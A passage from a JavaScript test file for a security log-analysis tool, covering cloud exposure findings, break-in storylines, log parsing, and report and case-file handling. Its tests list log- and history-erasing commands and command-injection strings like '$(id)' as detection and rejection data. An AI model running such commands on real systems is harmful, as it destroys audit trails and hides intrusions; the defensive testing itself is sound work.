  for (const f of [open(443, 443), open(80, 80), open(22, 22, { ipRanges: { items: [{ cidrIp: '192.0.2.0/24' }] } }), open(-1, -1, undefined, 'icmp'), open(22, 22, {})]) assert.equal(f, undefined);
});
test('open files case: a mistake, not a break-in, with who downloaded what and when it closed', () => {
  const c = caseOf('bucket'), f = c.findings.find(x => x.rule.id === 'storage-public'), a = shortAnswer(c);
  assert.equal(c.unparsed.length, 0); assert.equal(f.key, 'ivy.t'); assert.equal(f.severity, 4);
  assert.match(f.summary, /Full public-access block recorded 4\.7 h.*6 successful anonymous object-read record\(s\) from 192\.0\.2\.88, 203\.0\.113\.77, 198\.51\.100\.140/);
  assert.equal(a.title, 'Public-access block recorded'); assert.match(a.text, /6 successful anonymous object read records from 3 addresses/);assert.match(a.text,/Current access is not established/);
  assert.deepEqual(storageDetails(f)[0].reads.map(e=>e.n),[10,13,14,15,16,18]);assert.equal(storageDetails(f)[0].block.n,20);
  const cut = analyze(example('bucket').split('\n').filter(l => !/PutBucketPublicAccessBlock|ANONYMOUS/.test(l)).join('\n')), b = shortAnswer(cut);
  assert.equal(b.title, 'Broad cloud access grant recorded'); assert.match(b.text, /No matching successful anonymous object reads/); assert.match(b.next[0], /Verify current permissions.*client-orders before changing access/);
});
test('cloud grant during an unrelated suspicious activity story has read-only verification, not a blind change', () => {
  const denied = ['ListUsers', 'ListRoles', 'ListKeys', 'GetSecretValue', 'ListTrails'].map(n => aws(n, {}, { errorCode: 'AccessDenied' }));
  const c = analyze([...denied, aws('PutBucketPolicy', bucketPolicy('*'))].join('\n'));
  assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  const steps=responsePlan(c.storylines[0]), check=steps.find(p=>p.commands.some(x=>x.text.includes('aws s3api get-bucket-policy-status --bucket files')));
  assert.ok(check);assert.match(check.text,/If sharing was not intended, verify the correct account/);
  assert.doesNotMatch(steps.flatMap(p=>p.commands.map(x=>x.text)).join('\n'),/put-public-access-block|modify-snapshot-attribute/);
  assert.ok(steps.some(p=>/If unauthorized access or disclosure is confirmed, assess notification/.test(p.text)));assert.ok(!steps.some(p=>/Work out what data left/.test(p.text)));
  const practice=caseOf('bucket'), opening=practice.findings.find(f=>f.rule.id==='storage-public');
  const combined={...c.storylines[0],findings:[...c.storylines[0].findings.filter(f=>f.rule.id!=='storage-public'), opening]};
  const path=attackPath(combined).flatMap(x=>x.items.map(i=>i.name));assert.ok(path.includes('ivy.t'));assert.ok(!path.includes('marco.d'));assert.ok(!path.includes('anonymous'));
  assert.match(commandsFor('storage-review','snap-1234',[one(aws('PutBucketPolicy',{...bucketPolicy('*'),bucketName:'snap-1234'}))])[0].text,/aws s3api get-public-access-block --bucket snap-1234/);
  for (const bad of ['a;b', '$(id)', '-x', 'a b']) {assert.deepEqual(commandsFor('unshare', bad, [{ parser: 'json', fields: { arn: 'x' } }]), [], bad);assert.deepEqual(commandsFor('storage-review',bad,[one(aws('PutBucketPolicy',bucketPolicy('*')))]),[],bad);}
});

const gcloud = (service, methodName, resourceName, payload = {}) => JSON.stringify({ timestamp: '2026-12-21T10:00:00Z', logName: 'projects/p/logs/cloudaudit.googleapis.com%2Factivity', protoPayload: { serviceName: `${service}.googleapis.com`, methodName, resourceName, authenticationInfo: { principalEmail: 'ivy@shop.example' }, requestMetadata: { callerIp: '192.0.2.31' }, ...payload } });
const grants = (...bindingDeltas) => ({ serviceData: { policyDelta: { bindingDeltas } } });
test('Google Cloud: files opened to everyone are flagged, narrower sharing is not', () => {
  const share = (d, more, service = 'storage') => analyze(gcloud(service, 'storage.setIamPermissions', 'projects/_/buckets/files', { ...grants({ action: 'ADD', role: 'roles/storage.objectViewer', ...d }), ...more }));
  const open = share({ member: 'allUsers' }), a = shortAnswer(open);
  assert.ok(ids(open).includes('storage-public')); assert.match(a.text, /ivy@shop\.example recorded a broad access grant on Google Cloud bucket files/);assert.match(a.text,/these logs may omit reads/);
  const authOnly=share({member:'allAuthenticatedUsers'});assert.ok(ids(authOnly).includes('storage-public'));assert.equal(shortAnswer(authOnly).title,'Broad signed-in access grant recorded');
  for (const r of [share({ member: 'user:bo@shop.example' }), share({ member: 'allUsers', action: 'REMOVE' }), share({ member: 'allUsers', condition: { title: 'x' } }), share({ member: 'allUsers' }, { status: { code: 7 } })]) assert.ok(!ids(r).includes('storage-public'));
  const shut = analyze([gcloud('storage', 'storage.setIamPermissions', 'projects/_/buckets/files', grants({ action: 'ADD', member: 'allUsers' })), gcloud('storage', 'storage.setIamPermissions', 'projects/_/buckets/files', grants({ action: 'REMOVE', member: 'allUsers' })).replace('T10:', 'T12:')].join('\n'));
  assert.match(shut.findings[0].summary, /Grant removal recorded; full privacy is not established/);assert.equal(storageDetails(shut.findings[0])[0].block,null);assert.equal(storageDetails(shut.findings[0])[0].removals[0].n,2);assert.equal(shortAnswer(shut).title,'Broad cloud access grant recorded');
});
test('Google Cloud: firewall, logging and account changes', () => {
  const wall = (request, method = 'v1.compute.firewalls.insert') => ids(analyze(gcloud('compute', method, 'projects/p/global/firewalls/a', { request: { name: 'a', sourceRanges: ['0.0.0.0/0'], alloweds: [{ IPProtocol: 'tcp', ports: ['22'] }], ...request } }))).includes('cloud-firewall');
  assert.ok(wall({})); assert.ok(wall({ alloweds: [{ IPProtocol: 'all' }] }, 'beta.compute.firewalls.patch')); assert.ok(wall({ sourceRanges: ['::/0'] }));
  for (const r of [{ sourceRanges: ['192.0.2.0/24'] }, { direction: 'EGRESS' }, { disabled: true }, { alloweds: [{ IPProtocol: 'tcp', ports: ['443'] }] }, { alloweds: [{ IPProtocol: 'icmp' }] }, { alloweds: undefined }]) assert.ok(!wall(r), JSON.stringify(r));
  const sink = (call, more) => one(gcloud('logging', `google.logging.v2.ConfigServiceV2.${call}`, 'projects/p/sinks/s', more)).type;
  assert.equal(sink('DeleteSink'), 'Cloud logging disabled'); assert.equal(sink('CreateSink'), 'Cloud API call');
  assert.equal(sink('UpdateSink', { request: { sink: { disabled: true } } }), 'Cloud logging disabled'); assert.equal(sink('UpdateSink'), 'Cloud API call');
  assert.equal(one(gcloud('cloudresourcemanager', 'SetIamPolicy', 'projects/p', { serviceData: { policyDelta: { auditConfigDeltas: [{ action: 'REMOVE' }] } } })).type, 'Cloud logging disabled');
  const owner = one(gcloud('cloudresourcemanager', 'SetIamPolicy', 'projects/p', grants({ action: 'ADD', role: 'roles/owner', member: 'user:bo@shop.example' })));
  assert.deepEqual([owner.type, owner.fields.target, owner.fields.group], ['Policy attached', 'bo@shop.example', 'roles/owner']);
  assert.equal(one(gcloud('login', 'google.login.LoginService.loginFailure', 'x')).type, 'Failed login');
  assert.equal(one(gcloud('storage', 'storage.objects.get', 'projects/_/buckets/b/objects/a/c.csv')).fields.path, 'b/a/c.csv');
});
test('Google Cloud: internal callers are not addresses, and odd records do not break it', () => {
  for (const callerIp of ['private', 'gce-internal-ip', undefined]) assert.equal(one(gcloud('storage', 'x', 'y', { requestMetadata: { callerIp } })).src, undefined);
  assert.equal(one(gcloud('storage', 'x', 'y', { requestMetadata: { callerIp: '2001:db8::1' } })).src, '2001:db8::1');
  assert.equal(one(gcloud('storage', 'x', 'y', { authenticationInfo: null, requestMetadata: null, request: null, serviceData: null })).user, 'unknown');
});
test('backup robot case: one break-in, with commands for the accounts and nothing for the admin', () => {
  const c = caseOf('robot'), plan = responsePlan(c.storylines[0]), cmds = plan.flatMap(p => p.commands.map(x => x.text)), at = '@northwind-demo.iam.gserviceaccount.com';
  assert.equal(c.unparsed.length, 0); assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.ok(!c.findings.some(f => /rosa/.test(f.key)));
  assert.deepEqual(pathOf(example('robot')), [['203.0.113.91'], ['backup-bot' + at], ['billing-sync' + at]]); assert.equal(shortName('billing-sync' + at), 'billing-sync@northwind-demo');
  assert.ok(cmds.includes(`gcloud iam service-accounts disable billing-sync${at}`)); assert.ok(plan.some(p => p.text.startsWith('Switch off the keys for backup-bot')));
  assert.ok(!/billing-sync|backup-bot|rosa/.test(makeRedactor(c.events, c.lines)(example('robot'))), 'every account is hidden');
  const google = [{ parser: 'json', fields: { cloud: 'Google Cloud' } }];
  assert.equal(commandsFor('unshare', 'files', google)[0].text, 'gcloud storage buckets update gs://files --public-access-prevention');
  for (const [a, t] of [['unshare', 'a;b'], ['unshare', 'projects/p/global/images/x'], ['firewall', '$(id)'], ['reset', 'ivy@shop.example'], ['disable', 'a;b@p.iam.gserviceaccount.com']]) assert.deepEqual(commandsFor(a, t, google), [], t);
});

// The same break-in, saved the way other tools save it, must give the same answer.
const rewrap = (text, journal, web) => text.split('\n').map(line => {
  const j = line.match(/^(\S+T\S+) (\S+) ([\w-]+)(?:\[(\d+)\])?: ?(.*)$/), w = line.match(/^(\S+) \S+ \S+ \[/);
  return j && journal ? journal(j) : w && web ? web(line, parseLogs(line).events[0]) : line;
}).join('\n');
const journalLine = ([, at, host, program, pid, says]) => JSON.stringify({ __REALTIME_TIMESTAMP: String(Date.parse(at) * 1000), _HOSTNAME: host, SYSLOG_IDENTIFIER: program, _PID: pid, MESSAGE: says });
const story = r => r.findings.map(f => [f.rule.id, f.key, f.evidence.map(e => e.n)]);

test('logs wrapped in JSON give the same findings as plain ones', () => {
  const plain = SCENARIOS.find(s => s.id === 'breach').text, want = story(analyze(plain));
  const caddy = (line, e) => JSON.stringify({ level: 'info', ts: e.time.time / 1000, logger: 'http.log.access', msg: 'handled request', request: { remote_ip: e.src, client_ip: e.src, method: e.fields.method, host: 'shop.example', uri: e.fields.path, headers: { 'User-Agent': [e.fields.agent] } }, status: e.fields.status, size: e.fields.bytes });
  const docker = (line, e) => JSON.stringify({ log: line + '\n', stream: 'stdout', time: new Date(e.time.time).toISOString() });
  const site = line => `shop.example:443 ${line}`;
  for (const web of [caddy, docker, site]) {
    const text = rewrap(plain, journalLine, web); assert.notEqual(text, plain);
    assert.deepEqual(story(analyze(text)), want, web.name);
  }
  const quiet = SCENARIOS.find(s => s.id === 'benign').text;
  assert.deepEqual(story(analyze(rewrap(quiet, journalLine, caddy))), story(analyze(quiet)));
});

test('wrapped lines Signal cannot read are listed as unread', () => {
  const p = parseLogs(['{"log":"hello\\n","stream":"stdout","time":"2026-11-30T08:07:00Z"}',
    '{"__REALTIME_TIMESTAMP":"1764491524000000","_HOSTNAME":"web-01","SYSLOG_IDENTIFIER":"demo","MESSAGE":null}'].join('\n'));
  assert.equal(p.events.length, 0); assert.deepEqual(p.unparsed.map(l => l.n), [1, 2]);
});

test('journal messages stored as bytes, and Docker lines without a year, keep their details', () => {
  const says = 'Failed password for root from 203.0.113.42 port 50122 ssh2';
  const e = one(JSON.stringify({ __REALTIME_TIMESTAMP: '1764491524000000', _HOSTNAME: 'web-01', SYSLOG_IDENTIFIER: 'sshd-session', MESSAGE: [...Buffer.from(says)] }));
  assert.deepEqual([e.type, e.user, e.src, e.host, e.time.time, e.time.clock], ['Failed login', 'root', '203.0.113.42', 'web-01', 1764491524000, 'abs']);
  const d = one(JSON.stringify({ log: `Nov 30 08:12:04 web-01 sshd[1]: ${says}\n`, stream: 'stdout', time: '2026-11-30T08:12:04.5Z' }));
  assert.deepEqual([d.host, d.time.clock, d.time.time], ['web-01', 'abs', Date.UTC(2026, 10, 30, 8, 12, 4, 500)]);
});

test('JSON access logs from Traefik and Nginx keep the address, path and status', () => {
  const lines = [{ ClientHost: '203.0.113.42', ClientUsername: '-', DownstreamStatus: 404, DownstreamContentSize: 19, RequestMethod: 'GET', RequestPath: '/.env', time: '2026-11-30T08:12:04Z' },
    { time_local: '30/Nov/2026:08:12:04 +0000', remote_addr: '203.0.113.42', remote_user: '', request: 'GET /.env HTTP/1.1', status: '404', body_bytes_sent: '19' }];
  for (const l of lines) { const e = one(JSON.stringify(l)); assert.deepEqual([e.type, e.src, e.user, e.fields.path, e.fields.status, e.fields.bytes, e.time.time], ['Web request', '203.0.113.42', undefined, '/.env', 404, 19, Date.UTC(2026, 10, 30, 8, 12, 4)]); }
  assert.equal(parseLogs('203.0.113.42 - John Smith [30/Nov/2026:08:07:00 +0000] "GET / HTTP/1.1" 200 12').unparsed.length, 1);
});

test('erased Linux logs: wiping and stopping fire; housekeeping does not', () => {
  const hit = c => analyze(sudoLine(c)).findings.find(f => f.rule.id === 'traces-erased');
  for (const c of ['/usr/bin/rm -rf /var/log/', '/usr/bin/rm -f /var/log/auth.log', '/usr/bin/rm /var/log/auth.log*', '/usr/bin/rm -rf /var/log/*', '/usr/bin/shred -u /var/log/secure', '/usr/bin/truncate -s 0 /var/log/wtmp', '/usr/bin/sed -i /203.0.113.7/d /var/log/auth.log', "/bin/sh -c '> /var/log/syslog'", 'cat /dev/null > /var/log/messages', '/usr/bin/cp /dev/null /var/log/btmp', '/usr/bin/tee /var/log/auth.log', '/usr/bin/rm -rf /var/log/journal/3f2a', '/usr/bin/find /var/log -type f -delete', '/usr/bin/journalctl --vacuum-time=1s', '/usr/bin/journalctl --rotate --vacuum-size=1K',
    '/usr/bin/rm -f /home/kim/.bash_history', '/usr/bin/ln -sf /dev/null /root/.bash_history', "/bin/bash -c 'history -c'"]) { assert.equal(hit(c)?.severity, 4, c); assert.ok(!ids(analyze(sudoLine(c))).includes('risky-sudo') || !/rm|sed/.test(c), `one command, one finding: ${c}`); }
  for (const c of ['/usr/bin/systemctl stop rsyslog', '/usr/bin/systemctl disable --now rsyslog.service', '/usr/sbin/service rsyslog stop', '/usr/bin/pkill -9 rsyslogd']) assert.equal(hit(c)?.severity, 3, c);
  for (const c of ['/usr/bin/rm /var/log/auth.log.4.gz', '/usr/bin/rm /var/log/syslog-20261101', '/usr/bin/rm -f /var/log/nginx/access.log', '/usr/bin/rm /var/log/*.gz', '/usr/bin/find /var/log -name *.gz -delete', '/usr/bin/find /var/log -mtime +30 -delete', '/usr/bin/journalctl --vacuum-time=30d', '/usr/bin/journalctl --vacuum-size=500M', '/usr/bin/tail -f /var/log/auth.log', '/usr/bin/grep x /var/log/syslog > /tmp/x', '/usr/bin/tee -a /var/log/syslog', '/usr/bin/sed -n 1,5p /var/log/syslog', '/usr/bin/systemctl restart rsyslog', '/usr/bin/systemctl status rsyslog', '/usr/bin/docker run --rm -v /var/log:/logs alpine', 'echo hi >> /var/log/messages', '/usr/bin/rm /tmp/x; ls /var/log', '/usr/bin/app 2>/var/log/syslog', '/usr/bin/chmod 640 /var/log/auth.log', '/usr/bin/cp /var/log/auth.log /root/copy.log']) assert.equal(hit(c), undefined, c);
});
test('wiped logs case: the erasing is part of the break-in', () => {
  const c = caseOf('wiped'), [s] = c.storylines;
  assert.equal(c.unparsed.length, 0); assert.equal(shortAnswer(c).level, 'high'); assert.equal(s.src, '203.0.113.77');
  assert.ok(!c.findings.some(f => ['hana', 'root'].includes(f.key)), 'the admin and hourly jobs are harmless');
  assert.match(narrate(s).map(p => p.text).join(' '), /nina erased the system logs and command history and stopped the log service on files-01, to hide what happened\./);
  assert.ok(responsePlan(s).some(p => /Turn logging back on for files-01/.test(p.text)));
  assert.ok(attackPath(s).some(x => x.items.some(i => i.did.some(d => d.text === 'Logs erased'))));
});

test('every shared function a module calls is imported there', () => {
  const dir = new URL('../js/', import.meta.url), code = Object.fromEntries(readdirSync(dir).filter(f => f.endsWith('.js')).map(f => [f, readFileSync(new URL(f, dir), 'utf8')]));
  const shared = new Set(Object.values(code).flatMap(c => [...c.matchAll(/^export (?:async )?(?:function\*?|const|let|class) ([\w$]+)/gm)].map(m => m[1])));
  const missing = (c, name) => new RegExp(`(?<![\\w$.'"\`-])${name}\\(`).test(c) && !new RegExp(`import \\{[^}]*\\b${name}\\b[^}]*\\}|(?:function\\*?|const|let|class) ${name}\\b|[,(]\\s*${name}\\s*(?:=|,|\\)\\s*=>)`).test(c);
  assert.ok(shared.has('minOf') && missing('x = minOf([1]);', 'minOf') && !missing("import { minOf } from './rules.js'; x = minOf([1]);", 'minOf'));
  for (const [file, c] of Object.entries(code)) assert.deepEqual([...shared].filter(name => missing(c, name)), [], file);
});

import { reviewProofs, recheckVerdicts, importedCase, portableCaseFile } from '../js/cases.js';

test('own-computer replacement preserves drafts on empty, heading-only or oversized selections', () => {
  const draft = 'earlier draft with exact spaces  '; const a = 'new log A', b = 'new log B';
  for (const parts of [[],[''],['  \n','\t']]) {
    assert.deepEqual(planImportedLogs(draft,parts,true),{text:draft,accepted:false});
    assert.deepEqual(planImportedLogs(draft,parts),{text:draft,accepted:false});
  }
  const heading=planImportedLogs(draft,[INPUT_BOUNDARY],true);
  assert.equal(heading.text,draft);assert.equal(heading.accepted,false);assert.match(heading.problem,/kept/);
  const huge=planImportedLogs(draft,['one line\n'.repeat(100001)],true);
  assert.equal(huge.text,draft);assert.equal(huge.accepted,false);assert.match(huge.problem,/100,000/);
  const atLimit = 'log line\n'.repeat(100000);
  assert.deepEqual(planImportedLogs(draft,[atLimit],true),{text:atLimit.trimEnd(),accepted:true});
  assert.deepEqual(planImportedLogs(draft,[a,b],true),{text:joinLogInputs([a,b]),accepted:true});
  assert.deepEqual(planImportedLogs(draft,[a,b]),{text:joinLogInputs([draft,a,b]),accepted:true});
  // Unrecognized but nonblank log text still goes to coverage rather than being discarded.
  assert.deepEqual(planImportedLogs(draft,['unrecognized log'],true),{text:'unrecognized log',accepted:true});
});

test('portable case files reopen only by themselves and cannot become mixed raw log lines', () => {
  const log = '2026-12-27T18:00:01Z server sshd[100]: Accepted publickey for demo from 192.0.2.1 port 50200 ssh2';
  const valid = JSON.stringify({tool:'Signal',case:'Training case',log,findings:[]});
  const alone = portableCaseFile(valid, 'saved.JSON', true);
  assert.equal(alone.data.raw, log);
  assert.equal(alone.data.name, 'Training case');
  const other = {name:'normal.json',text:JSON.stringify({message:'normal log',eventID:3})};
  const saved = {name:'saved.json',text:valid};
  for (const files of [[saved, other],[other,saved]]) {
    const decisions = files.map(f=>portableCaseFile(f.text,f.name,false));
    assert.equal(decisions[files.indexOf(other)],null);
    assert.deepEqual(decisions[files.indexOf(saved)],{notice:'saved.json: Select this case file on its own to reopen it.'});
  }
  assert.deepEqual(portableCaseFile(valid,'archive/saved.json',false),{notice:'archive/saved.json: Select this case file on its own to reopen it.'});
  for(const text of ['{ malformed',JSON.stringify({tool:'Signal',log,findings:null}),other.text]) {
    assert.equal(portableCaseFile(text,'ordinary.json',true),null);
    assert.equal(portableCaseFile(text,'ordinary.json',false),null);
  }
  // Extension behavior is unchanged for ordinary text files.
  assert.equal(portableCaseFile(valid,'ordinary.txt',true),null);
});

test('rechecking retains reviews only when the complete proof and parsed clock match', () => {
  const e = { n: 1, raw: 'first', time: { time: 1, clock: 'local', label: 'no zone' }, type: 'Login' };
  const a = { id: 'a', title: 'Finding', summary: 'Exactly this', severity: 2, confidence: 'medium', evidence: [e] };
  const b = { ...a, id: 'b' };
  const verdicts = { a: 'confirmed', b: 'benign', gone: 'benign' };
  const prior = reviewProofs([a,b], verdicts, true);
  assert.deepEqual(recheckVerdicts([a,b], verdicts, prior, true), { verdicts: {a:'confirmed',b:'benign'}, cleared: 1 });
  for (const changed of [
    {...a, evidence: [{...e, raw:'other'}]},
    {...a, evidence: [{...e, n:2}]},
    {...a, evidence: [{...e, time:{...e.time, clock:'abs'}}]},
    {...a, evidence: [e, {...e,n:2}]},
    {...a, severity:3}, {...a, summary:'Different evidence'}
  ]) assert.deepEqual(recheckVerdicts([changed,b], verdicts, prior, true), {verdicts:{b:'benign'},cleared:2});
  assert.deepEqual(verdicts, { a:'confirmed', b:'benign', gone:'benign' });
  const saved = reviewProofs([a,b], verdicts);
  assert.deepEqual(recheckVerdicts([a,b], verdicts, JSON.parse(JSON.stringify(saved))), {verdicts:{a:'confirmed',b:'benign'},cleared:1});
  assert.deepEqual(recheckVerdicts([{...a,evidence:[{...e,time:{...e.time,clock:'abs'}}]},b], verdicts, saved), {verdicts:{b:'benign'},cleared:2});
  assert.equal(saved.a.includes('"first"'), false, 'saved proof does not duplicate original raw text');
  assert.deepEqual(reviewProofs([a,b], verdicts, false, 'first'), saved);
  assert.deepEqual(reviewProofs([a,b], verdicts, false, 'changed'), {}, 'do not stamp a review for changed intake text');
});

test('reports preserve clock groups without inventing a year, zone or chronology', () => {
  const c = { ...caseOf('breach'), name: 'Clock-safe case', cfg: DEFAULTS, caseNotes: '', notes: {} };
  const original = c.findings.find(f => f.evidence.length >= 4 && c.storylines.some(s => s.findings.includes(f)));
  assert.ok(original);
  const clocks = [
    { time: Date.UTC(2026, 11, 24, 8), clock: 'abs', label: 'UTC' },
    { time: Date.UTC(2026, 11, 24, 9), clock: 'local', label: 'no zone' },
    { time: Date.UTC(2000, 11, 24, 10), clock: 'local', label: 'no year or zone' },
    null,
  ];
  const evidence = original.evidence.slice(0, 4).map((e, i) => ({ ...e, time: clocks[i] }));
  const changed = { ...original, evidence };
  const mixed = { ...c, log: 'original log', events: evidence, findings: c.findings.map(f => f === original ? changed : f),
    storylines: c.storylines.map(s => ({ ...s, findings: s.findings.map(f => f === original ? changed : f) })),
    unparsed: [{ n: 1000, raw: 'unknown line' }] };
  const j = JSON.parse(toJSON(mixed)), f = j.findings.find(f => f.id === original.id);
  assert.deepEqual(j.events.map(e => [e.time, e.clockGroup]), [
    ['2026-12-24T08:00:00Z', 'abs'], ['2026-12-24T09:00:00', 'dated-local'], ['12-24T10:00:00', 'yearless'], [null, null]
  ]);
  assert.equal(f.first, 'n/a'); assert.equal(f.last, 'n/a'); assert.equal(f.clockGroup, null); assert.equal(f.untimedEvidence, 1);
  assert.deepEqual(f.windows.map(w => [w.clockGroup, w.first, w.last, w.lines]), j.events.slice(0, 3).map(e => [e.clockGroup, e.time, e.time, 1]));
  assert.deepEqual(f.evidenceLines, evidence.map(e => e.n)); assert.equal(j.log, 'original log');
  assert.equal(j.storylines.find(s => s.findings.includes(original.id)).clockGroup, null);
  const md = toMarkdown(mixed), html = toHTML(mixed), message = toMessage(mixed);
  for (const report of [md, html]) {
    assert.match(report, /UTC: 2026-12-24T08:00:00Z/);
    assert.match(report, /Local \(no time zone\): 2026-12-24T09:00:00/);
    assert.match(report, /Local \(no year or zone\): 12-24T10:00:00/);
    assert.match(report, /1 line without a known time/);
    assert.doesNotMatch(report, /2000-12-24T10:00:00|2026-12-24T09:00:00Z/);
    assert.match(report, /Times cannot be put in one order/);
  }
  assert.match(message, /time order not established/); assert.match(message, /couldn't read 1 line/);
  assert.doesNotMatch(message, /What happened|happened after getting in/);
  const dated = { ...c, findings: [{ ...original, evidence: [evidence[1]] }] };
  const single = JSON.parse(toJSON(dated)).findings[0];
  assert.equal(single.first, '2026-12-24T09:00:00'); assert.equal(single.last, single.first);
  assert.equal(single.clockGroup, 'dated-local');
});

test('portable JSON case files verify old verdicts and preserve reasoning', () => {
  const raw = SCENARIOS.find(s => s.id === 'breach').text;
  const r = analyze(raw), f = r.findings[0];
  const verdicts = { [f.id]: 'benign' }, notes = { [f.id]: 'Verified with the administrator' };
  const c = { ...r, name: 'Case', cfg: DEFAULTS, log: raw, verdicts, notes, caseNotes: 'Follow-up' };
  const exported = JSON.parse(toJSON(c));
  const reopened = importedCase(exported);
  assert.equal(reopened.raw, raw); assert.equal(reopened.caseNotes, 'Follow-up');
  assert.deepEqual(reopened.notes, notes); assert.deepEqual(reopened.verdicts, verdicts); assert.equal(reopened.reviewRaw, true);
  assert.deepEqual(recheckVerdicts(analyze(reopened.raw).findings, reopened.verdicts, reopened.reviewProofs, reopened.reviewRaw), { verdicts, cleared: 0 });
  const changed = r.findings.map(x => x === f ? { ...x, evidence: x.evidence.map((e, i) => i ? e : { ...e, raw: e.raw + ' changed' }) } : x);
  assert.deepEqual(recheckVerdicts(changed, reopened.verdicts, reopened.reviewProofs, reopened.reviewRaw), { verdicts: {}, cleared: 1 });
  const stale = importedCase(JSON.parse(toJSON({ ...c, log: 'Different text' })));
  assert.deepEqual(stale.reviewProofs, {}, 'never stamp a review against edited intake');
  const legacy = importedCase({ ...exported, reviewProofs: undefined });
  assert.deepEqual(recheckVerdicts(r.findings, legacy.verdicts, legacy.reviewProofs, legacy.reviewRaw), { verdicts: {}, cleared: 1 });
  assert.deepEqual(legacy.notes, notes);
  const redacted = JSON.parse(toJSON(c, { redacted: true }));
  assert.equal(redacted.redacted, true); assert.ok(!Object.hasOwn(redacted, 'reviewProofs'));
  const red = importedCase({ ...redacted, reviewProofs: exported.reviewProofs });
  assert.deepEqual(red.reviewProofs, {}, 'redacted files cannot reuse proof even if supplied');
  assert.deepEqual(red.notes, notes);
  assert.deepEqual(red.importedNotes, [{ id: f.id, title: f.title, note: notes[f.id] }]);
  assert.equal(importedCase({ tool: 'Signal', log: raw, findings: null }), null);
});

test('inferred follow-on findings only join a source when their whole evidence shares a known clock', () => {
  const src = '203.0.113.4', ms = Date.UTC(2026, 11, 24, 8);
  const t = (clock, offset = 0) => clock === 'untimed' ? null : { time: ms + offset, clock: clock === 'abs' ? 'abs' : 'local', label: clock === 'yearless' ? 'local · no year or zone' : clock };
  const configurations = [
    ['success-after-fail', 'src', src, 'Initial Access', 'alice', {}],
    ['web-exploit', 'src', src, 'Initial Access', 'www-data', { status: 200 }],
    ['lateral', 'user', 'alice', 'Lateral Movement', 'alice', {}],
    ['kerberoast', 'user', 'requester', 'Credential Access', 'alice', { service: 'alice' }],
    ['ssh-key-used', 'user', 'alice', 'Initial Access', 'alice', {}],
  ];
  for (const [id, entity, key, tactic, user, fields] of configurations) {
    function run(clockA, clockB, extra = null) {
      const a = { id: 'a', rule: { id, entity, attack: { tactic } }, key, srcs: [src], first: ms, last: ms, score: 10,
        evidence: [{ n: 1, ...(id === 'success-after-fail' ? { type: 'Successful login' } : {}), time: t(clockA), user, host: 'host', src, raw: 'example', fields }] };
      const b = { id: 'b', rule: { id: 'risky-sudo', entity: 'user', attack: { tactic: 'Privilege Escalation' } }, key: user,
        first: ms + 5000, last: ms + 5000, score: 10, evidence: [{ n: 2, time: t(clockB, 5000), user, host: 'host', raw: 'example', fields: {} }] };
      if (extra) b.evidence.push({ ...b.evidence[0], n: 3, time: t(extra, 6000) });
      const s = buildStorylines([a,b], [...a.evidence,...b.evidence], DEFAULTS);
      return { linked: Boolean(b.linkedVia), combined: s.some(x => x.findings.includes(a) && x.findings.includes(b)) };
    }
    for (const clock of ['abs', 'dated-local', 'yearless']) assert.deepEqual(run(clock,clock), { linked: true, combined: true }, id + ' same ' + clock);
    for (const [a,b,extra] of [['abs','dated-local'], ['dated-local','yearless'], ['yearless','dated-local'], ['abs','untimed'], ['untimed','abs'], ['untimed','untimed'], ['abs','abs','yearless']]) {
      assert.deepEqual(run(a,b,extra), { linked: false, combined: false }, id + ' ' + [a,b,extra]);
    }
  }
});

test('source handoffs do not connect accounts or keys across unrelated clocks', () => {
  const ms = Date.UTC(2026, 11, 24, 8), A = '203.0.113.4';
  const t = (clock, offset) => clock === 'untimed' ? null : { time: ms + offset, clock: clock === 'abs' ? 'abs' : 'local', label: clock === 'yearless' ? 'no year or zone' : clock };
  for (const kind of ['pivot', 'account', 'key']) {
    const B = kind === 'pivot' ? '10.1.2.3' : '198.51.100.9';
    function run(clockA, clockB, earlier = false) {
      const sourceFinding = (id, rule, entity, tactic, src, key, user, offset, clock, fields = {}) => ({
        id, rule: { id: rule, entity, attack: { tactic } }, key, srcs: [src], first: ms + offset, last: ms + offset, score: 10,
        evidence: [{ n: id === 'a' ? 1 : 2, ...(rule === 'success-after-fail' ? { type: 'Successful login' } : {}), src, host: 'host', user, time: t(clock, offset), fields, raw: 'example' }]
      });
      const a = kind === 'pivot' ? sourceFinding('a','success-after-fail','src','Initial Access',A,A,'alice',0,clockA)
        : sourceFinding('a',kind === 'account' ? 'account-change' : 'ssh-key-added','user','Persistence',A,'alice','admin',0,clockA,{target:'alice'});
      const b = sourceFinding('b',kind === 'key' ? 'ssh-key-used' : 'risky-sudo','user','Privilege Escalation',B,'alice','alice',earlier ? -5000 : 5000,clockB);
      const result = buildStorylines([a,b],[...a.evidence,...b.evidence],DEFAULTS);
      return result.some(s => s.src === A && s.also.includes(B) && s.findings.includes(a) && s.findings.includes(b));
    }
    for (const clock of ['abs', 'dated-local', 'yearless']) assert.equal(run(clock,clock), true, kind + ' ' + clock);
    for (const [a,b] of [['abs','dated-local'],['dated-local','yearless'],['yearless','dated-local'],['untimed','untimed'],['abs','untimed']]) assert.equal(run(a,b), false, kind + ' ' + [a,b]);
    assert.equal(run('abs','abs',true),false,kind+' earlier than trigger');
  }
});

test('redacted finding evidence uses case-wide aliases and keeps only exact supporting line numbers', () => {
  const other = { n: 1, src: '198.51.100.7', user: 'other-user', host: 'other-host', raw: '198.51.100.7 other-user other-host unrelated' };
  const evidence = Array.from({length: 75}, (_, i) => ({ n: 2 + i * 2, src: '203.0.113.4', user: 'case-user', host: 'case-host',
    raw: `case-host case-user 203.0.113.4 detail ${i}` }));
  const f = { evidence, title: 'Not exported', notes: 'Not exported' };
  const all = [other, ...evidence], fn = makeRedactor(all, all);
  const red = findingEvidenceText(f, fn);
  assert.equal(red, numberedLogText(evidence, fn));
  assert.equal(red.split('\n').filter(Boolean).length, 75);
  assert.deepEqual(red.split('\n').filter(Boolean).map(line => line.split('\t')[0]), evidence.map(e => `L${e.n}`));
  assert.match(red, /host-2 user-2 ip-2 detail 74/);
  assert.doesNotMatch(red, /case-host|case-user|203\.0\.113\.4|unrelated|Not exported/);
  assert.equal(findingEvidenceText(f), numberedLogText(evidence), 'original text export is unchanged');
});

test('AI request gate ignores stale success and stale failure without disturbing a newer request', () => {
  const gate = createEvidenceRequestGate();
  assert.equal(gate.pending(), false);
  const old = gate.begin();
  assert.ok(old && gate.pending() && gate.current(old));
  assert.equal(gate.begin(), null, 'no duplicate request after a harmless rerender');
